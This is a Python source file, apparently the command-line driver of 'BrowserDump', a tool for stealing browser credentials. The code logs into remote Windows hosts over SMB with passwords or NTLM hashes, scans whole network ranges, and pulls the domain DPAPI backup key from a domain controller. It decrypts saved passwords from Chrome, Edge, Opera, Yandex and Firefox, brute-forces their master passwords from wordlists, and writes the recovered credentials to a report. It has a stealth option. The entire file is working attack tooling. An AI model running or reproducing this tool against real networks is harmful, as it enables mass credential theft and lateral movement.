            return sum(1 for line in mk_output.read_text().splitlines()
                       if line.strip() and not line.startswith("#") and ":" in line)
        return 0
    except (subprocess.TimeoutExpired, Exception):
        return 0


def cmd_run(args):
    """Full pipeline: collect + keys + extract + report."""
    import subprocess

    import ipaddress

    host = args.host
    targets = [host] if host else []

    if args.targets:
        with open(args.targets, "r") as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    targets.append(line)

    if getattr(args, "scope", None):
        try:
            net = ipaddress.ip_network(args.scope, strict=False)
            targets.extend(str(ip) for ip in net.hosts())
        except ValueError:
            print(_red("[!] Invalid CIDR: %s") % args.scope, file=sys.stderr)
            sys.exit(1)

    # Deduplicate targets preserving order
    seen = set()
    targets = [t for t in targets if t and not (t in seen or seen.add(t))]

    if not targets:
        print(_red("[!] No targets specified"), file=sys.stderr)
        sys.exit(1)

    # Determine mode
    has_dc = bool(getattr(args, "dc", None))
    has_pvk = bool(getattr(args, "pvk", None))
    use_backup_key = has_dc or has_pvk

    # ── Session directory ──
    ts_slug = datetime.datetime.now().strftime("%Y-%m-%d_%H%M")
    if getattr(args, "dir", None):
        session_dir = Path(args.dir)
    elif args.session:
        session_dir = Path(args.session)
    elif len(targets) == 1:
        session_dir = Path("bd_%s_%s" % (targets[0], ts_slug))
    else:
        session_dir = Path("bd_%s" % ts_slug)
    session_dir.mkdir(parents=True, exist_ok=True)
    session_file = session_dir / "session.json"

    session = {"hosts": {}, "credentials": []}
    if args.resume and session_file.exists():
        with open(session_file) as f:
            session = json.load(f)
        _info("Resuming session from %s" % session_file)
        targets = [t for t in targets if session["hosts"].get(t, {}).get("status") != "done"]

    # ── Global banner ──
    _banner_global(targets, args.username, args.domain)

    # ── Pre-scan: filter hosts with port 445 open ──
    if len(targets) > 1:
        scan_method = "socket"
        if getattr(args, "nmap", False):
            scan_method = "nmap"
        elif getattr(args, "masscan", False):
            scan_method = "masscan"

        _step("Pre-scan port 445 (%s)" % scan_method)
        _info("Scanning %d hosts..." % len(targets))

        if scan_method == "nmap":
            alive = _prescan_nmap(targets)
        elif scan_method == "masscan":
            alive = _prescan_masscan(targets)
        else:
            alive = _prescan_socket(targets)

        filtered = len(targets) - len(alive)
        _ok("Alive: %s  │  Filtered: %s" % (
            _green(str(len(alive))),
            _dim(str(filtered)) if filtered else _dim("0"),
        ))
        if not alive:
            _fail("No hosts with port 445 open")
            sys.exit(1)
        targets = alive

    # Calculate steps per host
    # Steps: collect, masterkeys, decrypt (3 per host) + report (1 global)
    pvk_path = None

    # ── Domain backup key (once, before host loop) ──
    if has_pvk:
        pvk_path = Path(args.pvk)
        if not pvk_path.exists():
            print(_red("[!] PVK file not found: %s") % pvk_path, file=sys.stderr)
            sys.exit(1)
        _step("Domain backup key")
        _ok("Using provided PVK: %s" % pvk_path)

    elif has_dc:
        _step("Domain backup key")
        if not args.domain:
            _fail("--dc requires -d DOMAIN (e.g. -d contoso.local)")
            sys.exit(1)
        _info("Fetching from DC: %s  (domain: %s)" % (args.dc, args.domain))
        pvk_path = _fetch_backup_key(
            args.dc, args.username, args.password,
            args.domain, args.hashes, session_dir,
        )
        if pvk_path:
            _ok("Backup key saved: %s" % pvk_path)
        else:
            _fail("Could not fetch backup key from DC")
            _info("Try manually:")
            _info("  impacket-dpapi backupkey -t %s '%s/%s:%s' --export" % (
                args.dc, args.domain, args.username, args.password))
            _info("  browserdump run ... --pvk backupkey.pvk")
            sys.exit(1)
        step_offset = 1  # noqa: F841 - used conceptually

    all_results = []
    all_attention = {"locked": [], "key_mismatch": []}
    skipped = 0

    for host_idx, target in enumerate(targets, 1):
        _host_header(target, host_idx, len(targets))

        session["hosts"].setdefault(target, {"status": "pending"})

        host_dir = session_dir / target
        blobs_dir = host_dir / "blobs"
        mk_file = host_dir / "masterkeys.mkf"

        # ── Step A: Quick browser check (no download) ──
        if not args.no_download:
            browser_map = _quick_browser_check(
                target, args.username, args.password, args.domain, args.hashes,
            )
            if browser_map is None:
                _fail("SMB connect/auth failed")
                session["hosts"][target]["status"] = "failed"
                _save_session(session, session_file)
                continue
            if not browser_map:
                _info("No browser data → " + _dim("skip"))
                session["hosts"][target]["status"] = "skipped"
                skipped += 1
                _save_session(session, session_file)
                continue

            users_with_browsers = list(browser_map.keys())
            browser_count = sum(len(v) for v in browser_map.values())
            has_v20 = False

            _ok("%d users, %d browsers" % (len(users_with_browsers), browser_count))
        else:
            users_with_browsers = None  # download skipped, use whatever exists

        # Create host dir only after confirming there's something to do
        host_dir.mkdir(parents=True, exist_ok=True)

        # ── Step B: Collect blobs ──
        print(_bold("  │ Collect"))

        if not args.no_download:
            collect_cmd = [
                sys.executable, str(Path(_MODULES_DIR) / "collect.py"),
                target, "--download", str(blobs_dir),
            ]
            if args.username:
                collect_cmd += ["-u", args.username]
            if args.password:
                collect_cmd += ["-p", args.password]
            if args.domain:
                collect_cmd += ["-d", args.domain]
            if args.hashes:
                collect_cmd += ["-H", args.hashes]
            if not args.password and not args.hashes:
                collect_cmd += ["--no-pass"]
            if args.history_flag:
                collect_cmd += ["--history"]
            try:
                r = subprocess.run(
                    collect_cmd, timeout=60,
                    stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True,
                )
                if r.returncode == 0:
                    _ok("Download complete")
                else:
                    _warn("collect exited with code %d" % r.returncode)
                    if r.stderr:
                        for line in r.stderr.strip().split("\n")[:3]:
                            _info(_dim(line.strip()))
            except subprocess.TimeoutExpired:
                _fail("Collect timed out")
                session["hosts"][target]["status"] = "failed"
                _save_session(session, session_file)
                continue
        else:
            _info("Skipping download (--no-download)")

        if blobs_dir.is_dir():
            summary = _scan_blobs_summary(blobs_dir)
            print()
            _print_collect_table(summary, blobs_dir)

            # Detect v20 from downloaded Local State files
            has_v20 = False
            for u in summary:
                if u == "__cng__":
                    continue
                row = summary[u]
                for val in row.values():
                    if isinstance(val, str) and "²⁰" in val:
                        has_v20 = True
                        break

        # ── Check if blobs have actual passwords before downloading master keys ──
        cred_users = _check_downloaded_creds(blobs_dir) if blobs_dir.is_dir() else {}

        if not cred_users:
            _info("All credential stores empty → " + _dim("skip"))
            import shutil
            if host_dir.exists():
                shutil.rmtree(host_dir, ignore_errors=True)
            session["hosts"][target]["status"] = "done"
            _save_session(session, session_file)
            continue

        # Show per-user summary with lock indicators
        total_pw = sum(info["count"] for info in cred_users.values())
        locked_parts = []
        for u, info in sorted(cred_users.items()):
            label = "%s(%d)" % (u, info["count"])
            if info.get("yandex_locked"):
                label += " " + _yellow("🔒yandex")
            if info.get("firefox_locked"):
                label += " " + _yellow("🔒firefox")
            locked_parts.append(label)
        _ok("%d users with %d password entries: %s" % (
            len(cred_users), total_pw, ", ".join(locked_parts),
        ))

        # Warn about locked browsers
        any_locked = any(
            info.get("yandex_locked") or info.get("firefox_locked")
            for info in cred_users.values()
        )
        if any_locked:
            for u, info in sorted(cred_users.items()):
                if info.get("yandex_locked"):
                    _warn("%s/yandex — master password set → use " % u + _bold("browserdump yandex-brute"))
                if info.get("firefox_locked"):
                    _warn("%s/firefox — Primary Password set → use " % u + _bold("browserdump firefox-brute"))

        # ── Step C: Download + decrypt master keys ──
        print(_bold("  │ Master keys"))

        if not mk_file.exists() or mk_file.stat().st_size < 10:
            _info("Downloading master keys for %d users..." % len(cred_users))
            mk_raw_dir = _download_raw_masterkeys(
                target, args.username, args.password,
                args.domain, args.hashes, host_dir,
            )

            if mk_raw_dir:
                raw_count = sum(1 for _ in mk_raw_dir.rglob("*") if _.is_file())
                _ok("Raw files: %d" % raw_count)

                if use_backup_key and pvk_path:
                    _info("Decrypting with domain backup key...")
                    key_count = _convert_masterkeys(mk_raw_dir, mk_file, pvk_path=pvk_path)
                    if key_count:
                        _ok("Keys: %s  │  Source: backup key (.pvk)" % _bold(str(key_count)))
                    else:
                        _warn("No domain keys decrypted (host may have only local accounts)")
                else:
                    _info("Decrypting with user password (%s)..." % args.username)
                    key_count = _convert_masterkeys(
                        mk_raw_dir, mk_file, password=args.password,
                        user_filter=args.username,
                    )
                    if key_count:
                        _ok("Keys: %s  │  Source: user password" % _bold(str(key_count)))
            else:
                _warn("Could not download raw master keys")

        # System master keys — ONLY if v20 detected
        sys_mk_file = host_dir / "system_masterkeys.mkf"
        if has_v20 and (not sys_mk_file.exists() or sys_mk_file.stat().st_size < 10):
            mk_raw_dir_check = host_dir / "raw_masterkeys"
            sys_key_dir = mk_raw_dir_check / "Windows" if mk_raw_dir_check.is_dir() else None

            if sys_key_dir and sys_key_dir.is_dir():
                dpapi_hex = _get_dpapi_system(
                    target, args.username, args.password, args.domain, args.hashes,
                )
                if dpapi_hex:
                    import subprocess as _sp
                    _info("DPAPI_SYSTEM extracted, decrypting system keys...")
                    cmd = [
                        sys.executable, str(Path(_MODULES_DIR) / "masterkeys" / "mk_convert.py"),
                        "-e", str(sys_key_dir),
                        "--dpapi-system", dpapi_hex,
                        "-o", str(sys_mk_file),
                    ]
                    try:
                        _sp.run(cmd, timeout=30, stdout=_sp.DEVNULL, stderr=_sp.DEVNULL)
                    except Exception:
                        pass
                    if sys_mk_file.exists() and sys_mk_file.stat().st_size > 10:
                        sys_count = sum(1 for line in sys_mk_file.read_text().splitlines()
                                       if line.strip() and not line.startswith("#") and ":" in line)
                        _ok("System keys: %s  │  v20 ready" % _bold(str(sys_count)))

        if mk_file.exists() and mk_file.stat().st_size > 10:
            key_count = sum(1 for line in mk_file.read_text().splitlines()
                           if line.strip() and not line.startswith("#") and ":" in line)
            if key_count == 0:
                _fail("masterkeys.mkf is empty")
                session["hosts"][target]["status"] = "failed"
                _save_session(session, session_file)
                continue
        else:
            _fail("No master keys available")
            _info("Provide manually: %s" % mk_file)
            session["hosts"][target]["status"] = "failed"
            _save_session(session, session_file)
            continue

        # ── Step D: Decrypt passwords ──
        print(_bold("  │ Decrypt"))

        sys_mk_path = sys_mk_file if sys_mk_file.exists() and sys_mk_file.stat().st_size > 10 else None
        if blobs_dir.is_dir() and mk_file.exists():
            results, host_attention = _decrypt_all(blobs_dir, mk_file, target, args.verbose,
                                                    system_mk_file=sys_mk_path, locked_info=cred_users)
            all_results.extend(results)
            all_attention["locked"].extend(host_attention.get("locked", []))
            all_attention["key_mismatch"].extend(host_attention.get("key_mismatch", []))
        else:
            _fail("Missing blobs or master keys")

        session["hosts"][target]["status"] = "done"
        _save_session(session, session_file)

        if args.stealth:
            import time
            time.sleep(2)

    # ── Report ──
    if skipped:
        _info("Skipped %d hosts (no browser data)" % skipped)
    _step("Report")

    session["credentials"] = all_results

    creds_file = session_dir / "credentials.json"
    with open(creds_file, "w") as f:
        json.dump(all_results, f, indent=2, ensure_ascii=False)

    output_name = args.output or "report.html"
    if os.sep not in output_name and "/" not in output_name:
        output_path = str(session_dir / output_name)
    else:
        output_path = output_name
    fmt = "html" if output_path.endswith(".html") else args.format
    scope_label = getattr(args, "scope", None) or (args.host if args.host else None)
    _write_output(all_results, output_path, fmt, targets,
                  username=args.username, scope=scope_label, attention=all_attention)

    analysis = _print_summary(all_results, session_dir, output_path, targets)

    _save_session(session, session_file)
    print()


# ---------------------------------------------------------------------------
# Subcommand handlers (non-run)
# ---------------------------------------------------------------------------

def cmd_collect(args):
    """SMB download of browser credential files."""
    from collect import main as collect_main
    sys.argv = ["collect.py", args.host]
    if args.domain:
        sys.argv += ["-d", args.domain]
    if args.username:
        sys.argv += ["-u", args.username]
    if args.password:
        sys.argv += ["-p", args.password]
    if args.hashes:
        sys.argv += ["-H", args.hashes]
    if args.no_pass:
        sys.argv += ["--no-pass"]
    if args.download:
        sys.argv += ["--download", args.download]
    if args.history:
        sys.argv += ["--history"]
    if args.history_only:
        sys.argv += ["--history-only"]
    collect_main()


def cmd_keys(args):
    """Extract/convert DPAPI master keys."""
    from browserdump.masterkeys import convert
    results = convert(
        export_dir=args.export_dir,
        password=args.password,
        nthash=args.nthash,
        pvk=args.pvk,
        system_hive=args.system,
        security_hive=args.security,
        dpapi_system_hex=args.dpapi_system,
        user_filter=args.user,
        output=args.output,
        verbose=args.verbose,
    )
    if not args.output:
        for line in results:
            print(line)


def cmd_extract(args):
    """Decrypt passwords from a specific browser."""
    browser = args.browser.lower()

    if browser == "chrome":
        from chrome.chrome_extract import extract
        results = extract(
            blobs_dir=args.blobs, masterkeys_path=args.masterkeys,
            user=args.user, system_mk_path=args.system_mk,
            cng_key_path=args.cng_key, verbose=args.verbose,
            host=args.host_label or "",
        )
    elif browser == "edge":
        from edge.edge_extract import extract
        results = extract(
            blobs_dir=args.blobs, masterkeys_path=args.masterkeys,
            user=args.user, system_mk_path=args.system_mk,
            verbose=args.verbose, host=args.host_label or "",
        )
    elif browser == "opera":
        from opera.opera_extract import extract
        results = extract(
            blobs_dir=args.blobs, masterkeys_path=args.masterkeys,
            user=args.user, verbose=args.verbose, host=args.host_label or "",
        )
    elif browser == "yandex":
        from yandex.yandex_extract import extract
        ya_dir = Path(args.blobs)
        if args.user:
            ya_dir = ya_dir / args.user
        ya_dir = ya_dir / "yandex"
        results = extract(
            db_path=str(ya_dir / "Ya Passman Data"),
            local_state_path=str(ya_dir / "Local State"),
            key_a_hex=args.key_a, host=args.host_label or "",
            user=args.user or "", verbose=args.verbose,
        )
    elif browser == "firefox":
        from firefox.firefox_extract import extract
        # For firefox via extract, profile-dir is passed via --blobs + --user
        ff_dir = Path(args.blobs)
        if args.user:
            ff_dir = ff_dir / args.user
        # Find first profile dir with key4.db
        moz_base = ff_dir / "mozila_firefox"
        profile_dir = None
        if moz_base.is_dir():
            for pd in sorted(moz_base.iterdir()):
                if pd.is_dir() and (pd / "key4.db").is_file():
                    profile_dir = str(pd)
                    break
        if not profile_dir:
            print("No Firefox profile found in %s" % moz_base, file=sys.stderr)
            sys.exit(1)
        results = extract(profile_dir=profile_dir, verbose=args.verbose)
    else:
        print("Unknown browser: %s" % browser, file=sys.stderr)
        sys.exit(1)

    _output_results(results, args)


def cmd_firefox_brute(args):
    """Firefox Primary Password bruteforce (offline blobs or SMB)."""
    from firefox.firefox_brute import main as brute_main
    argv = ["firefox_brute.py"]
    if args.host:
        argv += [args.host]
        if args.username:
            argv += ["-u", args.username]
        if args.password:
            argv += ["-p", args.password]
        if args.domain:
            argv += ["--domain", args.domain]
    elif args.profile_dir:
        argv += ["-d", args.profile_dir]
    if args.master_password:
        argv += ["--master-password", args.master_password]
    elif args.wordlist:
        argv += ["--wordlist", args.wordlist]
    if args.verbose:
        argv += ["-v"]
    sys.argv = argv
    brute_main()


def cmd_yandex_brute(args):
    """Yandex master password bruteforce (offline blobs)."""
    from yandex.yandex_extract import extract
    db_path = args.db
    if not Path(db_path).exists():
        print("Error: DB not found: %s" % db_path, file=sys.stderr)
        sys.exit(1)

    results = extract(
        db_path=db_path,
        master_password=args.master_password if args.master_password else None,
        wordlist=args.wordlist if args.wordlist else None,
        verbose=args.verbose,
    )

    if not results:
        print("\n[!] No passwords decrypted.", file=sys.stderr)
        sys.exit(1)

    _output_results(results, args)


def cmd_batch(args):
    """Batch decrypt all Chromium browsers."""
    from browserdump.batch import batch_extract
    results = batch_extract(
        blobs_dir=args.blobs, masterkeys_path=args.masterkeys,
        system_mk_path=args.system_mk, cng_key_path=args.cng_key,
        verbose=args.verbose, host=args.host_label or "",
    )
    _output_results(results, args)


def cmd_history(args):
    """Display or classify browser history."""
    from browserdump.history import show, review
    if args.review:
        review(path=args.path, scope=args.scope, domain=args.domain, internal=args.internal)
    else:
        show(path=args.path, urls=args.urls, limit=args.limit, url_list=args.url_list)


# ---------------------------------------------------------------------------
# Output helpers
# ---------------------------------------------------------------------------

def _save_session(session, path):
    path.parent.mkdir(parents=True, exist_ok=True)
    with open(path, "w") as f:
        json.dump(session, f, indent=2)


def _write_output(results, output_path, fmt, targets=None, username=None, scope=None, attention=None):
    from lib.output import format_table, format_tsv, format_json, format_html
    from lib.analysis import analyze_credentials

    if fmt == "html":
        analysis = analyze_credentials(results)
        hosts_with_data = sorted(set(r.get("host", "") for r in results if r.get("host")))
        scope_str = scope or (", ".join(targets) if targets and len(targets) <= 5 else "%d hosts" % len(targets) if targets else "N/A")
        metadata = {
            "host": ", ".join(hosts_with_data) if hosts_with_data else "N/A",
            "timestamp": datetime.datetime.now(datetime.timezone.utc).isoformat(timespec="seconds"),
            "operator": username or "N/A",
            "scope": scope_str,
            "analysis": analysis,
            "attention": attention or {},
        }
        content = format_html(results, metadata=metadata)
    elif fmt == "json":
        content = format_json(results)
    elif fmt == "tsv":
        content = format_tsv(results)
    else:
        content = format_table(results)

    with open(output_path, "w", encoding="utf-8") as f:
        f.write(content)
    _ok("Report saved: %s" % _bold(output_path))


def _output_results(results, args):
    fmt = getattr(args, "format", "table")
    output = getattr(args, "output", None)
    if output:
        _write_output(results, output, fmt)
    else:
        from lib.output import print_results
        print_results(results, fmt=fmt)


# ---------------------------------------------------------------------------
# CLI parser
# ---------------------------------------------------------------------------

def main():
    parser = argparse.ArgumentParser(
        prog="browserdump",
        description="BrowserDump — Offline browser credential extraction framework",
    )
    parser.add_argument("--version", action="version", version="%(prog)s 1.0.0")
    subparsers = parser.add_subparsers(dest="command", help="Available commands")

    # --- collect ---
    p = subparsers.add_parser("collect", help="Download browser blobs from a host via SMB")
    p.add_argument("host"); p.add_argument("-d", "--domain", default="")
    p.add_argument("-u", "--username", default=""); p.add_argument("-p", "--password", default="")
    p.add_argument("-H", "--hashes", default=""); p.add_argument("--no-pass", action="store_true")
    p.add_argument("--download", metavar="DIR"); p.add_argument("--history", action="store_true")
    p.add_argument("--history-only", action="store_true")
    p.set_defaults(func=cmd_collect)

    # --- keys ---
    p = subparsers.add_parser("keys", help="Extract/convert DPAPI master keys")
    p.add_argument("-e", "--export-dir", required=True); p.add_argument("-p", "--password")
    p.add_argument("--nthash", metavar="HEX"); p.add_argument("--pvk", metavar="FILE")
    p.add_argument("--system", metavar="FILE"); p.add_argument("--security", metavar="FILE")
    p.add_argument("--dpapi-system", metavar="HEX"); p.add_argument("--user", metavar="NAME")
    p.add_argument("-o", "--output", metavar="FILE"); p.add_argument("-v", "--verbose", action="store_true")
    p.set_defaults(func=cmd_keys)

    # --- extract ---
    p = subparsers.add_parser("extract", help="Decrypt passwords from a specific browser")
    p.add_argument("--browser", required=True, choices=["chrome", "edge", "opera", "yandex", "firefox"])
    p.add_argument("-b", "--blobs", required=True, metavar="DIR")
    p.add_argument("-m", "--masterkeys", required=True, metavar="FILE")
    p.add_argument("--user", metavar="NAME"); p.add_argument("--system-mk", metavar="FILE")
    p.add_argument("--cng-key", metavar="PATH"); p.add_argument("--key-a", metavar="HEX")
    p.add_argument("--host-label", default=""); p.add_argument("-v", "--verbose", action="store_true")
    p.add_argument("-f", "--format", default="table", choices=["table", "json", "tsv", "html"])
    p.add_argument("-o", "--output", metavar="FILE")
    p.set_defaults(func=cmd_extract)

    # --- firefox-brute ---
    p = subparsers.add_parser("firefox-brute", help="Firefox Primary Password bruteforce (blobs or SMB)")
    p.add_argument("host", nargs="?", help="Target IP (SMB mode)")
    p.add_argument("-d", "--profile-dir", help="Profile dir with key4.db + logins.json (blobs mode)")
    p.add_argument("-u", "--username", default=""); p.add_argument("-p", "--password", default="")
    p.add_argument("--domain", default="")
    grp = p.add_mutually_exclusive_group(required=True)
    grp.add_argument("--master-password", dest="master_password", help="Check a specific password")
    grp.add_argument("--wordlist", help="Wordlist file for bruteforce")
    p.add_argument("-v", "--verbose", action="store_true")
    p.set_defaults(func=cmd_firefox_brute)

    # --- yandex-brute ---
    p = subparsers.add_parser("yandex-brute", help="Yandex master password bruteforce (offline blobs)")
    p.add_argument("-d", "--db", required=True, help='Path to "Ya Passman Data" SQLite DB')
    grp = p.add_mutually_exclusive_group(required=True)
    grp.add_argument("--master-password", dest="master_password", help="Check a specific password")
    grp.add_argument("--wordlist", help="Wordlist file for bruteforce")
    p.add_argument("-v", "--verbose", action="store_true")
    p.add_argument("-f", "--format", default="table", choices=["table", "json", "tsv", "html"])
    p.add_argument("-o", "--output", metavar="FILE")
    p.set_defaults(func=cmd_yandex_brute)

    # --- batch ---
    p = subparsers.add_parser("batch", help="Decrypt all Chromium browsers at once")
    p.add_argument("-b", "--blobs", required=True, metavar="DIR")
    p.add_argument("-m", "--masterkeys", required=True, metavar="FILE")
    p.add_argument("--system-mk", metavar="FILE"); p.add_argument("--cng-key", metavar="PATH")
    p.add_argument("--host-label", default=""); p.add_argument("-v", "--verbose", action="store_true")
    p.add_argument("-f", "--format", default="table", choices=["table", "json", "tsv", "html"])
    p.add_argument("-o", "--output", metavar="FILE")
    p.set_defaults(func=cmd_batch)

    # --- history ---
    p = subparsers.add_parser("history", help="Display or classify browser history")
    p.add_argument("-p", "--path", required=True, metavar="DIR")
    p.add_argument("--urls", action="store_true"); p.add_argument("--limit", type=int, default=0)
    p.add_argument("--url-list", metavar="FILE")
    p.add_argument("--review", action="store_true"); p.add_argument("--scope", metavar="FILE")
    p.add_argument("--domain", metavar="NAME"); p.add_argument("--internal", action="store_true")
    p.set_defaults(func=cmd_history)

    # --- run ---
    p = subparsers.add_parser("run", help="Full pipeline: collect + keys + extract + report")
    p.add_argument("host", nargs="?", help="Target IP or hostname")
    p.add_argument("--targets", metavar="FILE", help="File with target IPs (one per line)")
    p.add_argument("--scope", metavar="CIDR", help="Target network in CIDR notation (e.g. 192.168.0.0/24)")
    p.add_argument("-u", "--username", required=True)
    p.add_argument("-p", "--password", required=True)
    p.add_argument("-d", "--domain", default="")
    p.add_argument("-H", "--hashes", default="")
    p.add_argument("--dc", metavar="DC_IP", help="Domain Controller IP — auto-fetch DPAPI backup key via impacket")
    p.add_argument("--pvk", metavar="FILE", help="Domain backup key (.pvk) — decrypt ALL users' master keys")
    p.add_argument("--dir", metavar="NAME", help="Output directory name (default: bd_<IP>_<timestamp>)")
    p.add_argument("-o", "--output", metavar="FILE", help="Report filename (default: report.html)")
    p.add_argument("-f", "--format", default="table", choices=["table", "json", "tsv", "html"])
    p.add_argument("--session", metavar="DIR", help="Resume session from this directory")
    p.add_argument("--resume", action="store_true")
    p.add_argument("--no-download", action="store_true"); p.add_argument("--stealth", action="store_true")
    p.add_argument("--nmap", action="store_true", help="Use nmap for pre-scan instead of socket")
    p.add_argument("--masscan", action="store_true", help="Use masscan for pre-scan (requires sudo)")
    p.add_argument("--fast", action="store_true"); p.add_argument("--history-flag", action="store_true", dest="history_flag")
    p.add_argument("-v", "--verbose", action="store_true")
    p.set_defaults(func=cmd_run)

    args = parser.parse_args()

    if not args.command:
        parser.print_help()
        sys.exit(0)

    args.func(args)


if __name__ == "__main__":
    main()
